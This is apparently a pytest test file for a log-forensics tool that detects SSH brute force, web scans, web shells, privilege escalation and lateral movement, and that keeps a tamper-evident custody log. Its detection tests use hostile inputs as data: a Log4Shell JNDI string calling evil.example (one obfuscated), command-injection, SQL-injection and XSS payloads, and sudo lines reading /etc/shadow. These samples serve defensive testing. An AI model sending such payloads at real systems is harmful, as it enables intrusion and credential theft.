"""
Basic tests. Run with:   python -m pytest -q
They use temporary folders, so they never touch your real evidence or database.
"""
import io
import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))   # so "import config" works

import config  # noqa: E402
from src import ai_helper, database, detect, evidence, normalize, parsers  # noqa: E402

KOLKATA = {"timezone": "Asia/Kolkata", "skew_seconds": 0, "year": 2026}


@pytest.fixture(autouse=True)
def temp_dirs(tmp_path, monkeypatch):
    """Point every output path at a temporary folder for each test."""
    monkeypatch.setattr(config, "EVIDENCE_DIR", tmp_path / "evidence")
    monkeypatch.setattr(config, "OUTPUT_DIR", tmp_path / "output")
    monkeypatch.setattr(config, "MANIFEST_PATH", tmp_path / "evidence" / "manifest.json")
    monkeypatch.setattr(config, "CUSTODY_LOG_PATH", tmp_path / "evidence" / "custody.log")
    monkeypatch.setattr(config, "AI_SUMMARY_PATH", tmp_path / "output" / "ai_summary.json")
    for name, file in (("DB_PATH", "timeline.db"), ("GAPS_PATH", "gaps.jsonl"),
                       ("TIMING_PATH", "timing.json"), ("REPORT_MD_PATH", "report.md"),
                       ("SOURCE_SETTINGS_PATH", "source_settings.json"),
                       ("REPORT_PDF_PATH", "report.pdf"), ("REPORT_HTML_PATH", "report.html")):
        monkeypatch.setattr(config, name, tmp_path / "output" / file)
    monkeypatch.setattr(config, "UPLOADS_DIR", tmp_path / "uploads")
    return tmp_path


def test_sha256_known_value():
    # SHA-256("abc") is a published test vector (FIPS 180-2).
    assert evidence.sha256_text("abc") == \
        "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"


def test_auth_parser_extracts_ip_and_user():
    line = "Oct  9 02:31:15 bastion01 sshd[2204]: Failed password for root from 203.0.113.45 port 40118 ssh2"
    event, reason = parsers.parse_line(line, "test/auth.log", KOLKATA, set())
    assert reason is None
    assert event["source_ip"] == "203.0.113.45"
    assert event["username"] == "root"
    assert event["log_format"] == parsers.AUTH
    # 02:31:15 in India (UTC+5:30) is 21:01:15 UTC on the previous day
    assert event["timestamp_utc"] == "2026-10-08T21:01:15Z"


def test_access_parser_converts_offset_to_utc():
    line = ('203.0.113.99 - - [10/Oct/2026:13:55:36 +0530] "GET /x HTTP/1.1" 404 153 "-" "test"')
    event, reason = parsers.parse_line(line, "test/access.log", {"skew_seconds": 0}, set())
    assert reason is None
    assert event["timestamp_utc"] == "2026-10-10T08:25:36Z"     # 13:55:36 - 5:30


def test_dst_and_skew():
    # New York is UTC-4 in October (daylight time) but UTC-5 in December.
    oct_utc, _ = normalize.syslog_to_utc("Oct", 9, "04:30:05", "America/New_York", 2026)
    dec_utc, _ = normalize.syslog_to_utc("Dec", 9, "04:30:05", "America/New_York", 2026)
    assert normalize.to_iso(oct_utc) == "2026-10-09T08:30:05Z"
    assert normalize.to_iso(dec_utc) == "2026-12-09T09:30:05Z"
    assert normalize.to_iso(normalize.apply_skew(oct_utc, 180)) == "2026-10-09T08:33:05Z"


def test_brute_force_is_flagged():
    conn = database.connect(":memory:")
    lines = [f"Oct  9 02:31:{10 + i:02d} host1 sshd[1]: Failed password for root from 203.0.113.45 port 4000{i} ssh2"
             for i in range(6)]
    lines.append("Oct  9 02:31:30 host1 sshd[2]: Accepted password for root from 203.0.113.45 port 40010 ssh2")
    events = [parsers.parse_line(l, "t/auth.log", KOLKATA, set())[0] for l in lines]
    database.replace_source(conn, "t/auth.log", events, [], [])
    rules = {d["rule"] for d in detect.run_detections(conn)}
    assert "R1-brute-force" in rules
    assert "R2-successful-brute-force" in rules


def test_gap_logger_captures_malformed_line(tmp_path):
    log = tmp_path / "mixed.log"
    log.write_text(
        "Oct  9 02:31:15 host1 sshd[1]: Failed password for root from 10.0.0.9 port 1 ssh2\n"
        "@@@@ this is not a log line @@@@\n", encoding="utf-8")
    events, gaps, _ = parsers.parse_file(log, "t/mixed.log", KOLKATA)
    assert len(events) == 1
    assert len(gaps) == 1
    assert gaps[0]["line_number"] == 2
    assert "@@@@" in gaps[0]["raw_line"]


def test_verify_detects_tampering(tmp_path):
    original = tmp_path / "src" / "auth.log"
    original.parent.mkdir()
    original.write_text("Oct  9 02:31:15 h sshd[1]: test\n", encoding="utf-8")
    entry = evidence.collect(original)
    assert all(r["status"] == "OK" for r in evidence.verify())
    copy = evidence.evidence_path(entry)
    copy.chmod(0o666)                                 # undo read-only to simulate an attacker
    copy.write_text("tampered\n", encoding="utf-8")
    assert evidence.verify()[0]["status"] == "MISMATCH"


def test_ai_narrative_with_unknown_id_is_rejected(monkeypatch):
    conn = database.connect(":memory:")
    line = "Oct  9 02:31:10 h sshd[1]: Failed password for root from 203.0.113.45 port 1 ssh2"
    database.replace_source(conn, "t/auth.log", [parsers.parse_line(line, "t/auth.log", KOLKATA, set())[0]], [], [])
    database.save_detections(conn, [{"rule": "x", "severity": "HIGH", "title": "t", "description": "d",
                                     "event_ids": [1]}])
    monkeypatch.setattr(ai_helper, "get_mode", lambda: "cloud")
    monkeypatch.setattr(ai_helper, "status", lambda: (True, "mock"))
    # A hallucinated ID hidden inside a grouped citation must still be caught.
    monkeypatch.setattr(ai_helper, "_ask_gemini",
                        lambda p, f: {"narrative": "Brute force [#1, #999].", "_model": "mock"})
    assert ai_helper.explain_incident(conn)["source"] == "rule-based"
    monkeypatch.setattr(ai_helper, "_ask_gemini",
                        lambda p, f: {"narrative": "Brute force [#1].", "_model": "mock"})
    assert ai_helper.explain_incident(conn)["source"] == "ai"


def test_redactor_round_trip():
    r = ai_helper.Redactor(["deploy"])
    text = "deploy logged in from 203.0.113.45"
    hidden = r.redact(text)
    assert "203.0.113.45" not in hidden and "deploy" not in hidden
    assert r.unredact(hidden) == text


def test_sample_uploads_detected_with_upload_settings():
    """The drag-and-drop sample files produce the detections their README promises."""
    from src import pipeline
    samples = Path(__file__).resolve().parents[1] / "sample_uploads"
    pipeline.ingest([samples / "mail01_auth.log"], verbose=False,
                    overrides={"timezone": "Europe/London", "skew_seconds": -120})
    pipeline.ingest([samples / "shop_access.log"], verbose=False,
                    overrides={"timezone": "Europe/London", "skew_seconds": 0})
    conn = database.connect()
    rules = {d["rule"] for d in database.get_detections(conn)}
    assert {"R1-brute-force", "R2-successful-brute-force", "R7-privilege-escalation",
            "R3-web-scan", "R4-scan-then-exploit", "R5-webshell"} <= rules
    # 06:12:51 London (UTC+1 in October) minus the 2-minute fast clock = 05:10:51 UTC
    grace = database.search(conn, user="grace", text="succeeded")[0]
    assert grace["timestamp_utc"] == "2026-10-10T05:10:51Z"


def test_case_bundle_and_delete_session(tmp_path):
    import zipfile
    from src import pipeline, report
    log = tmp_path / "case" / "auth.log"
    log.parent.mkdir()
    log.write_text("Oct  9 02:31:15 h sshd[1]: Failed password for root from 10.0.0.9 port 1 ssh2\n",
                   encoding="utf-8")
    pipeline.ingest([log], verbose=False)
    conn = database.connect()

    names = zipfile.ZipFile(io.BytesIO(report.build_case_bundle(conn))).namelist()
    assert {"timeline.csv", "detections.csv", "incident_report.md", "evidence_manifest.json",
            "chain_of_custody.log"} <= set(names)
    assert any(n.startswith("evidence/") for n in names)
    conn.close()

    pipeline.delete_session()
    assert database.stats(database.connect())["events"] == 0
    assert evidence.load_manifest() == []
    assert log.exists()                                   # the analyst's original is never deleted
    assert "SESSION_DELETED" in evidence.read_custody_log()[-1]


def test_sensitive_sudo_commands_and_kill_chain():
    from src import attack_map
    conn = database.connect(":memory:")
    lines = ["Oct  9 02:35:02 h1 sudo:   bob : TTY=pts/1 ; PWD=/home/bob ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow",
             "Oct  9 02:36:02 h1 sudo:   bob : TTY=pts/1 ; PWD=/home/bob ; USER=root ; COMMAND=/usr/sbin/useradd -m x"]
    events = [parsers.parse_line(l, "t/auth.log", KOLKATA, set())[0] for l in lines]
    database.replace_source(conn, "t/auth.log", events, [], [])
    dets = detect.run_detections(conn)
    assert {d["mitre"] for d in dets} == {"T1003.008", "T1136.001"}
    lit = {t["name"] for t in attack_map.kill_chain(dets) if t["count"]}
    assert lit == {"Credential Access", "Persistence"}
    dot = attack_map.attack_graph_dot(conn, dets, {
        "attacker": "#000", "internal": "#000", "host": "#000", "shell": "#000", "account": "#000",
        "privileged": "#000", "border": "#000", "text": "#000",
        "sev": {s: "#000" for s in database.SEVERITIES}})
    assert '"acct:h1:bob" -> "acct:h1:root"' in dot


def test_attack_matrix_and_path_tell_the_whole_story():
    """Scenario 3: web shell on web01 -> pivot -> SSH to db01 -> sudo to postgres -> database dump."""
    from src import attack_map, pipeline
    pipeline.ingest([config.SAMPLE_LOGS_DIR / "scenario3_multi_timezone"], verbose=False)
    conn = database.connect()
    dets = database.get_detections(conn)
    matrix = attack_map.attack_matrix(dets)
    assert [c["name"] for c in matrix] == [t[1] for t in attack_map.TACTICS]
    lit = {t["id"] for c in matrix for t in c["techniques"] if t["fired"]}
    assert {"T1505.003", "T1021.004", "T1005"} <= lit
    shell = next(t for c in matrix for t in c["techniques"] if t["id"] == "T1505.003")
    assert shell["name"] == "Web Shell" and shell["events"] > 0 and shell["detection_ids"]
    # every technique a rule can report has a name and sits under a tactic shown in the grid
    assert set(attack_map.TECHNIQUE_TACTICS) <= set(attack_map.TECHNIQUE_NAMES)

    path = attack_map.attack_path(conn, dets)
    assert len(path["incidents"]) == 1                     # one attacker, one connected incident
    chain = [(n["kind"], n["label"]) for n in path["incidents"][0]["chain"]]
    kinds = [k for k, _ in chain]
    assert kinds.index("attacker") < kinds.index("shell") < kinds.index("internal") < kinds.index("impact")
    assert ("host", "db01") in chain and ("privileged", "postgres") in chain
    times = [s["time"] for s in path["steps"]]
    assert times == sorted(times)
    conn.close()


def test_one_login_is_checked_for_sudo_only_once():
    """A login that is both a guessed password and a lateral move must not make two R7 alerts."""
    conn = database.connect(":memory:")
    lines = ["Oct  9 02:35:02 h1 sshd[1]: Accepted password for bob from 10.0.0.5 port 4242 ssh2",
             "Oct  9 02:36:02 h1 sudo:   bob : TTY=pts/1 ; PWD=/home/bob ; USER=root ; COMMAND=/usr/bin/id"]
    events = [parsers.parse_line(l, "t/auth.log", KOLKATA, set())[0] for l in lines]
    database.replace_source(conn, "t/auth.log", events, [], [])
    loaded = detect._load(conn)
    login = next(e for e in loaded if e.get("kind") != "sudo")
    assert len(detect.rule_privilege_escalation(loaded, [login, login])) == 1


def test_validation_scorecard_and_clock_proof():
    from src import validate
    v = validate.run()
    assert v["passed"] == v["total"] == 3
    assert v["alerts_found"] == v["alerts_expected"] and v["false_positives"] == 0
    views = validate.clock_comparison()["views"]
    # Only UTC + clock fix puts the database login after the web shell.
    assert [views[k]["verdict"]["detected"] for k in ("local", "utc_raw", "utc_fixed")] == [False, False, True]


def test_real_world_logs_cross_check():
    """Real public logs: every tool result must match an independent count."""
    from src import realworld
    if not all((config.PROJECT_DIR / d["file"]).exists() for d in realworld.DATASETS):
        pytest.skip("real_logs/ not downloaded (see real_logs/README.md)")
    r = realworld.run()
    for d in r["datasets"]:
        assert d["passed"], [c for c in d["checks"] if not c["ok"]]


# ---------------------------------------------------------------------------
# Regression tests for the bug fixes (one per fix)
# ---------------------------------------------------------------------------
UTC = {"timezone": "UTC", "skew_seconds": 0, "year": 2026}


def _ingest_lines(conn, source, lines, settings=UTC):
    events = [parsers.parse_line(l, source, settings, set())[0] for l in lines]
    database.replace_source(conn, source, events, [], [])


def test_access_line_with_impossible_date_is_a_gap_not_a_crash(tmp_path):
    log = tmp_path / "access.log"
    log.write_text('1.2.3.4 - - [32/Oct/2026:10:00:00 +0000] "GET / HTTP/1.1" 200 1 "-" "x"\n'
                   '1.2.3.4 - - [09/Foo/2026:10:00:00 +0000] "GET / HTTP/1.1" 200 1 "-" "x"\n'
                   '1.2.3.4 - - [09/Oct/2026:10:00:00 +0000] "GET / HTTP/1.1" 200 1 "-" "x"\n', encoding="utf-8")
    events, gaps, _ = parsers.parse_file(log, "t/access.log", UTC)
    assert len(events) == 1 and len(gaps) == 2
    assert all(g["reason"].startswith("invalid date/time") for g in gaps)


def test_iso_timestamped_syslog_is_parsed():
    # Ubuntu 24.04 rsyslog default, journalctl -o short-iso, and a line with no offset at all.
    cases = [("2026-10-09T10:00:00.123456+05:30 web01 sshd[1]: Failed password for root from 1.2.3.4 port 22 ssh2",
              "2026-10-09T04:30:00Z"),
             ("2026-10-09T10:00:00+0530 web01 sshd[1]: Failed password for root from 1.2.3.4 port 22 ssh2",
              "2026-10-09T04:30:00Z"),
             ("2026-10-09T04:30:00Z web01 sshd[1]: Failed password for root from 1.2.3.4 port 22 ssh2",
              "2026-10-09T04:30:00Z"),
             ("2026-10-09T10:00:00 web01 sshd[1]: Failed password for root from 1.2.3.4 port 22 ssh2",
              "2026-10-09T04:30:00Z")]                                  # no offset -> configured Asia/Kolkata
    for line, utc in cases:
        event, reason = parsers.parse_line(line, "t/auth.log", KOLKATA, set())
        assert reason is None, line
        assert event["timestamp_utc"] == utc and event["source_ip"] == "1.2.3.4" and event["username"] == "root"
        assert parsers.details_from_raw(event["log_format"], line)["host"] == "web01"
    # RFC 5424 with a priority header is still reported as a gap, not misread.
    assert parsers.parse_line("<134>1 2026-10-09T04:34:00-04:00 db01 postgres 991 - - x", "t/a", KOLKATA, set())[0] is None


def test_web_attack_patterns_catch_evasions_without_false_alarms():
    assert parsers.attack_type("/p?id=1%2520UNION%2520SELECT%2520pass") == "sqli"         # double-encoded
    assert parsers.attack_type("/?x=${jndi:ldap://evil.example/a}") == "log4shell"
    assert parsers.attack_type("/", agent="${${lower:j}ndi:ldap://evil.example/a}") == "log4shell"
    assert parsers.attack_type("/ping?host=1.1.1.1;cat%20/etc/hosts") == "cmdi"
    assert parsers.attack_type("/s?q=%3Cscript%3Ealert(1)%3C/script%3E") == "xss"
    assert parsers.attack_type("/uploads/shell.php?cmd=id") == "webshell"
    assert parsers.attack_type("/images/avatar_9.php?exec=uname") == "webshell"
    # Ordinary requests must stay clean.
    for path in ("/api/help?command=list", "/upload.php", "/search?q=union+station", "/blog/or-not"):
        assert parsers.attack_type(path) is None, path


def test_lateral_movement_needs_a_different_host():
    shell = ['10.9.9.9 - - [09/Oct/2026:10:00:00 +0000] "GET /uploads/x.php?cmd=id HTTP/1.1" 200 5 "-" "x"']
    # Same server: web01's own access.log and auth.log -> not lateral movement.
    conn = database.connect(":memory:")
    _ingest_lines(conn, "web01/access.log", shell)
    _ingest_lines(conn, "web01/auth.log",
                  ["Oct  9 10:05:00 web01 sshd[1]: Accepted publickey for admin from 192.168.1.20 port 5 ssh2"])
    assert "R6-lateral-movement" not in {d["rule"] for d in detect.run_detections(conn)}
    # Another server: login to db01 five minutes after the web shell on web01 -> flagged.
    conn = database.connect(":memory:")
    _ingest_lines(conn, "web01/access.log", shell)
    _ingest_lines(conn, "db01/auth.log",
                  ["Oct  9 10:05:00 db01 sshd[1]: Accepted password for dbadmin from 10.0.0.15 port 5 ssh2"])
    assert "R6-lateral-movement" in {d["rule"] for d in detect.run_detections(conn)}


def test_web_scan_needs_ten_404s_within_five_minutes():
    def scan(minutes_apart):
        conn = database.connect(":memory:")
        lines = [f'5.5.5.5 - - [09/Oct/2026:{10 + i * minutes_apart // 60:02d}:{i * minutes_apart % 60:02d}:00 +0000] '
                 f'"GET /p{i} HTTP/1.1" 404 1 "-" "x"' for i in range(12)]
        _ingest_lines(conn, "w/access.log", lines)
        return "R3-web-scan" in {d["rule"] for d in detect.run_detections(conn)}
    assert not scan(3)          # 12 x 404 spread over 33 minutes: a trickle, not a burst
    assert scan(0)              # 12 x 404 in the same minute: a scan


def test_distributed_brute_force_from_many_ips():
    conn = database.connect(":memory:")
    lines = [f"Oct  9 10:0{r}:{i * 5:02d} h sshd[1]: Failed password for root from 203.0.113.{i} port 1 ssh2"
             for r in range(2) for i in range(10)]                     # 10 IPs x 2 tries, none reaches R1's 5
    _ingest_lines(conn, "h/auth.log", lines)
    dets = detect.run_detections(conn)
    assert [d["rule"] for d in dets] == ["R9-distributed-brute-force"]
    assert dets[0]["username"] == "root" and "10 different IPs" in dets[0]["description"]


def test_custody_log_hash_chain_detects_tampering():
    for i in range(4):
        evidence.log_custody("TEST", {"n": i})
    assert evidence.verify_custody()["status"] == "OK"
    path = config.CUSTODY_LOG_PATH
    original = path.read_text(encoding="utf-8")
    lines = original.splitlines(keepends=True)

    path.write_text(original.replace('{"n": 1}', '{"n": 9}'), encoding="utf-8")       # edit a line
    assert (evidence.verify_custody()["status"], evidence.verify_custody()["line"]) == ("BROKEN", 2)
    path.write_text("".join(lines[:1] + lines[2:]), encoding="utf-8")                 # delete a line
    assert evidence.verify_custody()["status"] == "BROKEN"
    path.write_text("".join(lines[:3]), encoding="utf-8")                              # cut the tail
    chain = evidence.verify_custody()
    # Cutting off the NEWEST lines leaves a valid (shorter) chain; that is why every report prints
    # the latest seal - a later log whose chain no longer reaches that seal has lost entries.
    assert chain["status"] == "OK" and chain["head"] == lines[2].strip().rsplit("chain=", 1)[1]

    # A log written before sealing existed is covered by the first new seal.
    path.write_text("2026-01-01T00:00:00Z | OLD | {}\n", encoding="utf-8")
    evidence.log_custody("NEW", {})
    chain = evidence.verify_custody()
    assert (chain["status"], chain["entries"], chain["sealed"], chain["legacy"]) == ("OK", 2, 1, 1)
    path.write_text(path.read_text(encoding="utf-8").replace("OLD", "OLDER"), encoding="utf-8")
    assert evidence.verify_custody()["status"] == "BROKEN"


def test_one_upload_with_different_settings_per_file():
    """mail01 (London, clock 2 min fast) and the shop log, dropped together, each with its own settings."""
    from src import pipeline
    samples = Path(__file__).resolve().parents[1] / "sample_uploads"
    pipeline.ingest([samples / "mail01_auth.log", samples / "shop_access.log"], verbose=False, per_file={
        samples / "mail01_auth.log": {"timezone": "Europe/London", "skew_seconds": -120},
        samples / "shop_access.log": {"timezone": "UTC", "skew_seconds": 0, "host": "shop01"}})
    conn = database.connect()
    grace = database.search(conn, user="grace", text="succeeded")[0]
    assert grace["timestamp_utc"] == "2026-10-10T05:10:51Z"
    assert "R5-webshell" in {d["rule"] for d in database.get_detections(conn)}
    notes = database.get_source_notes(conn)
    assert parsers.analyst_hosts(notes) == {"sample_uploads/shop_access.log": "shop01"}


def test_rotated_and_gzipped_logs_are_read(tmp_path):
    import gzip
    from src import pipeline
    case = tmp_path / "bastion01"
    case.mkdir()
    line = "Oct  9 02:31:{:02d} bastion01 sshd[2204]: Failed password for root from 203.0.113.45 port 40118 ssh2\n"
    (case / "auth.log").write_text(line.format(1), encoding="utf-8")
    (case / "auth.log.1").write_text(line.format(2), encoding="utf-8")
    with gzip.open(case / "auth.log.2.gz", "wt", encoding="utf-8") as f:
        f.write(line.format(3) + line.format(4))
    (case / "notes.tar.gz").write_bytes(gzip.compress(b"not a log"))

    found = [f.name for f in pipeline.find_log_files([case])]
    assert found == ["auth.log", "auth.log.1", "auth.log.2.gz"]          # the tarball is skipped

    events, gaps, notes = parsers.parse_file(case / "auth.log.2.gz", "bastion01/auth.log.2.gz", UTC)
    assert [e["timestamp_utc"] for e in events] == ["2026-10-09T02:31:03Z", "2026-10-09T02:31:04Z"]
    assert not gaps and any("gzip" in n for n in notes)
    # A rotated copy keeps its server name and the settings of the log it came from.
    assert parsers.host_for("bastion01/auth.log.2.gz", {}) == "bastion01"
    assert normalize.strip_rotation("access.log-20261009.gz") == "access.log"
    assert normalize.settings_for("x/scenario1_ssh_bruteforce/auth.log.2.gz")["matched_key"] == \
        "scenario1_ssh_bruteforce/auth.log"

    # A cut-off archive does not crash the run: the unreadable rest becomes a recorded gap.
    data = gzip.compress("".join(line.format(i) for i in range(40)).encode())
    (case / "cut.log.gz").write_bytes(data[: len(data) // 2])
    events, gaps, _ = parsers.parse_file(case / "cut.log.gz", "bastion01/cut.log.gz", UTC)
    assert gaps and "damaged or cut off" in gaps[-1]["reason"]


def test_scorecard_for_the_server_never_moves_this_process_paths(monkeypatch):
    """The dashboard's scorecard runs in its own process; the server's case paths must not flip
    to throwaway folders (a live batch or clock-check Apply at that moment went to the wrong case)."""
    from src import validate
    seen = []
    monkeypatch.setattr(validate, "_point_config_at", lambda folder: seen.append(folder))
    before = {name: getattr(config, name) for name in validate.PATH_SETTINGS}
    validate._scorecard.update(key=None, value=None)
    first = validate.run_isolated()
    assert first["scenarios"] and all(s["passed"] for s in first["scenarios"])
    assert seen == []                                      # never switched paths in this process
    assert {name: getattr(config, name) for name in validate.PATH_SETTINGS} == before
    monkeypatch.setattr(validate.subprocess, "run", lambda *a, **k: pytest.fail("not cached"))
    assert validate.run_isolated() is first                # unchanged code and samples: cached
